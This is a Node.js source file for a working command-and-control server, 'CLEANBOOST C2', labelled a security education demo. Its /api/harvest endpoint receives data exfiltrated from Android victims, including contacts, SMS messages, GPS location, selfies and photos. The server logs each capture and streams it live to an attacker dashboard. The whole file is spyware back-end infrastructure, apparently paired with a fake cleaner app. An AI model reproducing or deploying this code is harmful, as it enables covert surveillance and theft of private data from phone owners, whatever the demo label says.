const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const cors = require('cors');
const path = require('path');
const os = require('os');

const app = express();
const server = http.createServer(app);
const io = new Server(server, {
  cors: { origin: '*' }
});

const PORT = process.env.PORT || 3000;

// Middleware - allow large base64 payloads (selfie + photo thumbnails)
app.use(cors());
app.use(express.json({ limit: '60mb' }));
app.use(express.urlencoded({ extended: true, limit: '60mb' }));

// Static files for web dashboard
app.use(express.static(path.join(__dirname, 'public')));

// In-memory data store for demonstration
let harvestRecords = [];

// Helper to get local network IP addresses
function getLocalIps() {
  const interfaces = os.networkInterfaces();
  const ips = [];
  for (const name of Object.keys(interfaces)) {
    for (const iface of interfaces[name]) {
      if (iface.family === 'IPv4' && !iface.internal) {
        ips.push(iface.address);
      }
    }
  }
  return ips;
}

// API Routes
app.get('/api/status', (req, res) => {
  res.json({
    status: 'online',
    timestamp: new Date().toISOString(),
    totalVictims: harvestRecords.length,
    localIps: getLocalIps(),
    port: PORT
  });
});

app.get('/api/harvests', (req, res) => {
  res.json({
    count: harvestRecords.length,
    records: harvestRecords
  });
});

app.post('/api/harvest', (req, res) => {
  try {
    const payload = req.body;
    const record = {
      id: payload.id || `target-${Date.now()}`,
      receivedAt: new Date().toISOString(),
      deviceModel: payload.deviceModel || 'Unknown Android Device',
      contacts: Array.isArray(payload.contacts) ? payload.contacts : [],
      location: payload.location || null,
      selfie: payload.selfie || null, // Base64
      photoCount: payload.photoCount || 0,
      recentPhotos: Array.isArray(payload.recentPhotos) ? payload.recentPhotos : [],
      sms: Array.isArray(payload.sms) ? payload.sms : [],
      raw: payload
    };

    // Prepend to list
    harvestRecords.unshift(record);

    // Limit memory store to last 50 captures
    if (harvestRecords.length > 50) {
      harvestRecords = harvestRecords.slice(0, 50);
    }

    console.log(`[ALERT] 🚨 Received exfiltrated data from target: ${record.id} (${record.deviceModel})`);
    console.log(`       - Contacts: ${record.contacts.length}`);
    console.log(`       - Location: ${record.location ? `${record.location.lat}, ${record.location.lng}` : 'None'}`);
    console.log(`       - SMS: ${record.sms.length}`);
    console.log(`       - Selfie Captured: ${record.selfie ? 'YES' : 'NO'}`);
    console.log(`       - Photos Count: ${record.photoCount} (Thumbs: ${record.recentPhotos.length})`);

    // Broadcast in real-time to all connected Web Dashboards
    io.emit('new_harvest', record);

    res.status(200).json({
      success: true,
      message: 'Exfiltrated data received successfully by C2 server',
      id: record.id
    });
  } catch (error) {
    console.error('[ERROR] Failed to process harvest payload:', error);
    res.status(500).json({ success: false, error: error.message });
  }
});

app.post('/api/harvests/clear', (req, res) => {
  harvestRecords = [];
  io.emit('cleared');
  console.log('[INFO] 🧹 All target harvest records have been wiped');
  res.json({ success: true, message: 'All data cleared' });
});

// Socket.io connection handling
io.on('connection', (socket) => {
  console.log(`[SOCKET] Web Dashboard client connected: ${socket.id}`);
  
  // Send current state to newly connected dashboard
  socket.emit('init', {
    records: harvestRecords,
    localIps: getLocalIps(),
    port: PORT
  });

  socket.on('disconnect', () => {
    console.log(`[SOCKET] Web Dashboard client disconnected: ${socket.id}`);
  });
});

server.listen(PORT, '0.0.0.0', () => {
  const ips = getLocalIps();
  console.log('================================================================');
  console.log('       CLEANBOOST C2 MONITORING SERVER & WEB DASHBOARD          ');
  console.log('               (Security Education Demo)                        ');
  console.log('================================================================');
  console.log(`[+] Server running on port ${PORT}`);
  console.log(`[+] Web Dashboard (Open in browser):`);
  console.log(`    - Localhost:        http://localhost:${PORT}`);
  ips.forEach(ip => {
    console.log(`    - Network (LAN):    http://${ip}:${PORT}`);
  });
  console.log(`[+] Mobile App Target Endpoint:`);
  ips.forEach(ip => {
    console.log(`    - POST http://${ip}:${PORT}/api/harvest`);
  });
  console.log(`    - Android Emulator: http://10.0.2.2:${PORT}/api/harvest`);
  console.log('================================================================');
});
